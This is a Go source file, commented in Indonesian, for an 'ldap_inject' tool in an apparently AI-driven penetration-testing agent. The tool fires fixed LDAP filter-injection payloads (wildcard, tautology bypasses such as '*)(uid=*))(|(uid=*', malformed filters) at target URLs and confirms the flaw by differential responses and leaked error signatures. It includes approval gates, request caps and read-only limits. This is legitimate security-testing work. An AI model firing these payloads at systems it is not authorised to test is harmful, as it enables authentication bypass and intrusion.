package tools

// ldap_inject — konfirmasi LDAP injection (filter injection) + bukti
// diferensial bounded (T11).
//
// EKSPLOITASI NATIVE, BUKAN MCP (DESIGN/SECURITY.md §8, DESIGN/TOOLS.md §2):
//   - RiskLevel=high → gate manifest M-A: task diparkir pending_confirmation
//     sampai user menyetujui; model tidak bisa mem-bypass.
//   - Payload DAN filter dibangun tool dari korpus TETAP (wildcard, bypass,
//     error) — model hanya memilih target, titik injeksi, dan subset teknik;
//     tidak ada jalur mengirim filter arbitrer.
//   - Teknik 1 (wildcard): differential TRUE `*` (match-all) vs FALSE
//     `zz<rand>zz` (match-none); FALSE harus degraded; hit diverifikasi
//     ulang dengan rand KEDUA. Refleksi nilai FALSE ditolak (respons yang
//     meng-echo input tidak bisa diatribusikan ke evaluasi filter).
//   - Teknik 2 (bypass): dua filter tautologi tetap (`*)(uid=*))(|(uid=*`,
//     `*)(objectClass=*`) dengan gate differential + anti-echo yang sama.
//   - Teknik 3 (error): dua filter malformed tetap (`*)(`, `*)(uid=*`) →
//     signature error LDAP bocor (status ≥400), absen di baseline, payload
//     tidak ter-echo; verifikasi varian kedua.
//   - Query korpus READ-ONLY (semantik search/bind): tanpa modify/add,
//     tanpa enumerasi menyeluruh — berhenti pada param pertama yang
//     terkonfirmasi.
//   - Cap request keras per target.

import (
	"context"
	"errors"
	"fmt"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

// Batas runtime ldap_inject — keras, bukan saran.
const (
	// ldapInjectMaxReqPerTarget: anggaran request per target. Batas ATAS
	// satu pass penuh TANPA konfirmasi (semua param, semua payload):
	//
	//	baseline GET per param      exploitMaxParams x 1 = 8
	//	wildcard: pair (TRUE+FALSE) exploitMaxParams x 2 = 16
	//	bypass: 2 varian x pair     exploitMaxParams x 4 = 32
	//	error: 2 varian             exploitMaxParams x 2 = 16
	//	------------------------------------------------------------
	//	total (tanpa konfirmasi)                      = 72
	//
	// Verifikasi (rand kedua / varian kedua) memakai sisa anggaran (≤8);
	// bila habis, hit dihitung unverified_hits dengan catatan jujur.
	// TestLDAPInjectCapCoversFullPass menjaga angka ini tetap sinkron.
	ldapInjectMaxReqPerTarget = 80
)

// ldapErrorSigs: signature bocoran error LDAP di body (dicocokkan
// case-insensitive, urutan = prioritas bukti — package name dulu). Wajib
// disertai status ≥400 dan absen di baseline.
var ldapErrorSigs = []string{
	"javax.naming", "LDAPException", "Invalid DN syntax", "bad search filter",
}

// ldapFilter satu payload filter TETAP. tokens = fragmen mentah untuk
// gerbang anti-echo (kemunculan yang tidak ada di baseline = respons
// meng-echo payload, bukan mengevaluasi).
type ldapFilter struct {
	label  string
	value  string
	tokens []string
}

// ldapWildcardFilters: teknik wildcard — nilai `*` (match-all bila
// dievaluasi sebagai filter). Pembanding FALSE dibangun per run.
func ldapWildcardFilters() []ldapFilter {
	return []ldapFilter{{label: "wildcard", value: "*"}}
}

// ldapBypassFilters: dua filter tautologi tetap (korpus cheat-sheet).
func ldapBypassFilters() []ldapFilter {
	return []ldapFilter{
		{label: "bypass-uid", value: "*)(uid=*))(|(uid=*",
			tokens: []string{"*)(uid=*))(|(uid=*", "%2A%29%28uid%3D%2A%29%29%28%7C%28uid%3D%2A", ")(uid=*"}},
		{label: "bypass-class", value: "*)(objectClass=*",
			tokens: []string{"*)(objectClass=*", "%2A%29%28objectClass%3D%2A", ")(objectClass=*"}},
	}
}

// ldapErrFilters: dua filter malformed tetap (kurung tak seimbang).
// Varian kedua dipakai sebagai verifikasi.
func ldapErrFilters() []ldapFilter {
	return []ldapFilter{
		{label: "unbalanced-paren", value: "*)(", tokens: []string{"*)(", "%2A%29%28"}},
		{label: "unbalanced-uid", value: "*)(uid=*", tokens: []string{"*)(uid=*", "%2A%29%28uid%3D%2A"}},
	}
}

// LDAPInject membuat tool `ldap_inject`.
func LDAPInject() *registry.Tool {
	return &registry.Tool{
		Name:     "ldap_inject",
		Version:  "1.0.0",
		Category: "web",
		Kind:     registry.KindScanner,
		// O-2: high → gateway memarkir task untuk persetujuan user.
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed"},
		MaxTargets:  exploitMaxTargets,
		Description: "Confirm LDAP filter injection on user-approved URLs with a fixed, tool-built filter corpus: a wildcard differential (`*` match-all vs a random no-match value), two tautology bypass filters, and two malformed filters matched against LDAP error signatures. Hits are re-verified with a second random no-match value (or a second malformed variant); responses echoing the raw payload are rejected; read-only, no arbitrary filter relay, no writes; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target URL(s), http(s)://host/path?param=value (user-defined targets only); may reference a previous task with task:<task_id>"},
			{Name: "params", Type: registry.ParamString, Default: "",
				Description: "Comma-separated injection points (query parameter names) to focus on; names not present in the URL are added as new query params. Default: every query param in the URL (max 8)"},
			{Name: "techniques", Type: registry.ParamString, Default: "",
				Description: "Comma-separated subset: wildcard,bypass,error. Default: all three"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runLDAPInject,
	}
}

// ldapBaseline: respons nilai jinak untuk satu param (pembanding
// diferensial + gerbang signature error). body disimpan untuk gerbang
// anti-echo.
type ldapBaseline struct {
	status int
	length int
	sig    bool
	body   string
}

// ldapPoint: teknik yang terkonfirmasi pada satu param.
type ldapPoint struct {
	param     string
	technique string
	payload   string
	evidence  string
	url       string
}

// ldapInjectResult satu baris artifact ldap_inject.jsonl.
type ldapInjectResult struct {
	Target    string `json:"target"`
	Param     string `json:"param,omitempty"`
	Technique string `json:"technique,omitempty"`
	Payload   string `json:"payload,omitempty"`
	Evidence  string `json:"evidence,omitempty"`
	Requests  int    `json:"requests"`
	Note      string `json:"note,omitempty"`
}

type ldapInjectOutcome struct {
	result   ldapInjectResult
	rows     []registry.Row
	counters map[string]int64
	notes    []string
}

func runLDAPInject(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	want, err := exploitSubset(strParam(in.Params, "techniques", ""), []string{"wildcard", "bypass", "error"})
	if err != nil {
		return registry.Output{}, err
	}
	focus := exploitFocusParams(strParam(in.Params, "params", ""))

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []ldapInjectResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := ldapInjectOne(ctx, client, target, focus, want)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.Technique != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed ldap injection @ %s (param=%s teknik=%s payload=%s)",
				oc.result.Target, oc.result.Param, oc.result.Technique, oc.result.Payload))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada injeksi LDAP yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: korpus filter TETAP dibangun tool (wildcard `*`; bypass `*)(uid=*))(|(uid=*` dan `*)(objectClass=*`; error `*)(` dan `*)(uid=*`) — read-only, tanpa relay filter dari model",
		fmt.Sprintf("cap keras %d request/target, %d target", ldapInjectMaxReqPerTarget, exploitMaxTargets),
		"konfirmasi diferensial: baseline nilai jinak per param; TRUE (wildcard/bypass) harus beda dari FALSE `zz<rand>zz` yang degraded; hit diverifikasi rand KEDUA; respons yang meng-echo payload ditolak",
		"error-based: signature error LDAP wajib muncul dengan status ≥400 DAN absen di baseline DAN payload tidak ter-echo; verifikasi varian kedua",
		"berhenti pada param pertama yang terkonfirmasi (bukan enumerasi menyeluruh)",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "ldap_inject.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis ldap_inject.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "ldap_inject.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "ldap_inject", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// ldapInjectOne memproses satu target: baseline per param → wildcard →
// bypass → error. Deterministik: urutan param terurut, urutan teknik dan
// payload tetap.
func ldapInjectOne(ctx context.Context, c *vulnClient, target string, focus []string, want map[string]bool) ldapInjectOutcome {
	oc := ldapInjectOutcome{counters: map[string]int64{}}
	oc.result = ldapInjectResult{Target: target}
	used := 0
	finish := func() ldapInjectOutcome {
		oc.result.Requests = used
		oc.result.Note = strings.Join(oc.notes, "; ")
		return oc
	}
	fail := func(msg string) ldapInjectOutcome {
		oc.notes = append(oc.notes, msg)
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}

	params := exploitParamNames(target)
	if len(focus) > 0 {
		params = focus
	}
	if len(params) == 0 {
		oc.counters["skipped_no_params"]++
		oc.notes = append(oc.notes, "tidak ada query param di URL — sebutkan `params` untuk menargetkan nama param")
		return finish()
	}

	// Baseline per param: nilai jinak "1" — pembanding diferensial dan
	// gerbang signature error.
	baselines := map[string]ldapBaseline{}
	exhausted := false
	failed := 0
	for _, p := range params {
		u := injectParam(target, p, "1")
		status, _, body, err := exploitFetch(ctx, c, u, &used, ldapInjectMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			exhausted = true
			break
		}
		if err != nil {
			failed++
			continue
		}
		baselines[p] = ldapBaseline{status: status, length: len(body), sig: ldapSigPresent(body), body: body}
	}
	if len(baselines) == 0 {
		return fail("baseline tidak dapat diambil untuk semua param (target mati/timeout?)")
	}
	if failed > 0 {
		oc.counters["baseline_errors"] += int64(failed)
		oc.notes = append(oc.notes, fmt.Sprintf("%d dari %d baseline gagal diambil — param itu dilewati", failed, len(params)))
	}

	confirmed := false
	var point ldapPoint
	if !exhausted && want["wildcard"] {
		point, confirmed, exhausted = ldapTryDifferential(ctx, c, target, "wildcard", ldapWildcardFilters(), params, baselines, &used, &oc)
	}
	if !exhausted && !confirmed && want["bypass"] {
		point, confirmed, exhausted = ldapTryDifferential(ctx, c, target, "bypass", ldapBypassFilters(), params, baselines, &used, &oc)
	}
	if !exhausted && !confirmed && want["error"] {
		point, confirmed, exhausted = ldapTryError(ctx, c, target, params, baselines, &used, &oc)
	}

	if exhausted {
		oc.notes = append(oc.notes, "anggaran request habis sebelum semua teknik selesai — cakupan terbatas")
	}
	if confirmed {
		oc.result.Param = point.param
		oc.result.Technique = point.technique
		oc.result.Payload = point.payload
		oc.result.Evidence = point.evidence
		oc.counters["confirmed"]++
		oc.counters["confirmed_"+point.technique]++
		oc.rows = append(oc.rows, registry.Row{
			Target: point.url, State: "confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("LDAP injection (%s) di param %q (payload=%s) — %s", point.technique, point.param, point.payload, point.evidence)),
			Extra:  extraJSON(map[string]any{"param": point.param, "technique": point.technique, "payload": point.payload, "evidence": point.evidence}),
		})
	}
	return finish()
}

// ldapTryDifferential: teknik wildcard/bypass — pasangan TRUE (filter
// tautologi) + FALSE `zz<rand>zz` per param; hit harus lolos verifikasi
// pasangan KEDUA (rand baru) pada payload yang sama.
func ldapTryDifferential(ctx context.Context, c *vulnClient, target, technique string, filters []ldapFilter, params []string, baselines map[string]ldapBaseline, used *int, oc *ldapInjectOutcome) (ldapPoint, bool, bool) {
	for _, p := range params {
		bl, ok := baselines[p]
		if !ok {
			continue
		}
		for _, f := range filters {
			randF := exploitCanary()
			stT, bodyT, stF, bodyF, urlF, err := ldapPairFetch(ctx, c, target, p, f.value, randF, used)
			if errors.Is(err, errExploitBudget) {
				return ldapPoint{}, false, true
			}
			if err != nil {
				continue
			}
			ev, hit := ldapDifferentialHit(stT, bodyT, stF, bodyF, randF, bl, f.tokens)
			if !hit {
				continue
			}
			// Verifikasi: rand KEDUA (independen) pada payload yang sama.
			randF2 := exploitCanary()
			stT2, bodyT2, stF2, bodyF2, _, err2 := ldapPairFetch(ctx, c, target, p, f.value, randF2, used)
			if errors.Is(err2, errExploitBudget) {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: verifikasi terpotong anggaran request — hit tidak dilaporkan", p))
				return ldapPoint{}, false, true
			}
			if err2 != nil {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: hit pertama tidak bisa diverifikasi (pasangan kedua gagal)", p))
				continue
			}
			ev2, hit2 := ldapDifferentialHit(stT2, bodyT2, stF2, bodyF2, randF2, bl, f.tokens)
			if !hit2 {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: hit pertama gugur verifikasi pasangan kedua — tidak dilaporkan", p))
				continue
			}
			return ldapPoint{param: p, technique: technique, payload: f.label,
				evidence: ev + "; verifikasi rand kedua: " + ev2, url: urlF}, true, false
		}
	}
	return ldapPoint{}, false, false
}

// ldapTryError: filter malformed per param; hit harus lolos verifikasi
// varian KEDUA (payload lain) pada param yang sama.
func ldapTryError(ctx context.Context, c *vulnClient, target string, params []string, baselines map[string]ldapBaseline, used *int, oc *ldapInjectOutcome) (ldapPoint, bool, bool) {
	for _, p := range params {
		bl, ok := baselines[p]
		if !ok {
			continue
		}
		if bl.sig {
			// Halaman param ini memang sudah memuat signature error →
			// tidak bisa diatribusikan ke payload; skip jujur.
			oc.counters["baseline_gated"]++
			continue
		}
		fls := ldapErrFilters()
		for i, f := range fls {
			u := injectParam(target, p, f.value)
			status, _, body, err := exploitFetch(ctx, c, u, used, ldapInjectMaxReqPerTarget)
			if errors.Is(err, errExploitBudget) {
				return ldapPoint{}, false, true
			}
			if err != nil {
				continue
			}
			ev, hit := ldapErrHit(status, body, f, bl)
			if !hit {
				continue
			}
			// Verifikasi: varian KEDUA (payload lain) harus ikut bocor.
			f2 := fls[1-i]
			u2 := injectParam(target, p, f2.value)
			status2, _, body2, err2 := exploitFetch(ctx, c, u2, used, ldapInjectMaxReqPerTarget)
			if errors.Is(err2, errExploitBudget) {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: verifikasi terpotong anggaran request — hit tidak dilaporkan", p))
				return ldapPoint{}, false, true
			}
			if err2 != nil {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: hit pertama tidak bisa diverifikasi (varian kedua gagal)", p))
				continue
			}
			ev2, hit2 := ldapErrHit(status2, body2, f2, bl)
			if !hit2 {
				oc.counters["unverified_hits"]++
				oc.notes = append(oc.notes, fmt.Sprintf("%s: hit pertama gugur verifikasi varian kedua — tidak dilaporkan", p))
				continue
			}
			return ldapPoint{param: p, technique: "error", payload: f.label,
				evidence: ev + "; verifikasi varian kedua: " + ev2, url: u}, true, false
		}
	}
	return ldapPoint{}, false, false
}

// ldapPairFetch mengirim pasangan TRUE (filter tautologi) lalu FALSE
// (nilai no-match) untuk satu param, dihitung anggaran.
func ldapPairFetch(ctx context.Context, c *vulnClient, target, param, trueVal, falseVal string, used *int) (int, string, int, string, string, error) {
	uT := injectParam(target, param, trueVal)
	st, _, bodyT, err := exploitFetch(ctx, c, uT, used, ldapInjectMaxReqPerTarget)
	if err != nil {
		return 0, "", 0, "", "", err
	}
	uF := injectParam(target, param, falseVal)
	sf, _, bodyF, err := exploitFetch(ctx, c, uF, used, ldapInjectMaxReqPerTarget)
	if err != nil {
		return 0, "", 0, "", "", err
	}
	return st, bodyT, sf, bodyF, uF, nil
}

// ldapDifferentialHit: gerbang anti-echo + differential.
//   - FALSE yang meng-echo nilai rand-nya (tidak ada di baseline) = input
//     direfleksikan, bukan dievaluasi sebagai filter → tolak.
//   - TRUE yang memuat fragmen payload (tidak ada di baseline) = echo → tolak.
//   - Inti differential di exploit_common.go (exploitDifferential) — satu
//     definisi FP untuk NoSQL dan LDAP.
func ldapDifferentialHit(statusT int, bodyT string, statusF int, bodyF string, randF string, bl ldapBaseline, tokens []string) (string, bool) {
	if exploitTokensReflected(bodyF, []string{randF}, bl.body) {
		return "", false
	}
	if exploitTokensReflected(bodyT, tokens, bl.body) {
		return "", false
	}
	if !exploitDifferential(statusT, len(bodyT), statusF, len(bodyF), bl.length) {
		return "", false
	}
	return fmt.Sprintf("differential: baseline=%d (%dB), TRUE=%d (%dB), FALSE=%d (%dB)",
		bl.status, bl.length, statusT, len(bodyT), statusF, len(bodyF)), true
}

// ldapErrHit: gerbang konfirmasi teknik error untuk satu respons.
func ldapErrHit(status int, body string, f ldapFilter, bl ldapBaseline) (string, bool) {
	if bl.sig {
		return "", false
	}
	if exploitTokensReflected(body, f.tokens, bl.body) {
		return "", false
	}
	// Bocoran error LDAP nyaris selalu datang dengan status error; respons
	// 200 yang memuat teks serupa lebih mungkin halaman debug yang
	// meng-echo payload — tolak (FP lebih mahal dari FN).
	if status < 400 {
		return "", false
	}
	sig, ok := ldapSigMatch(body)
	if !ok {
		return "", false
	}
	return fmt.Sprintf("signature error %q bocor (status %d, payload %s)", sig, status, f.label), true
}

// ldapSigPresent: ada signature error LDAP di body (case-insensitive).
func ldapSigPresent(body string) bool {
	_, ok := ldapSigMatch(body)
	return ok
}

// ldapSigMatch: signature error LDAP pertama yang cocok di body.
func ldapSigMatch(body string) (string, bool) {
	for _, sig := range ldapErrorSigs {
		if exploitIndexFold(body, strings.ToLower(sig)) >= 0 {
			return sig, true
		}
	}
	return "", false
}
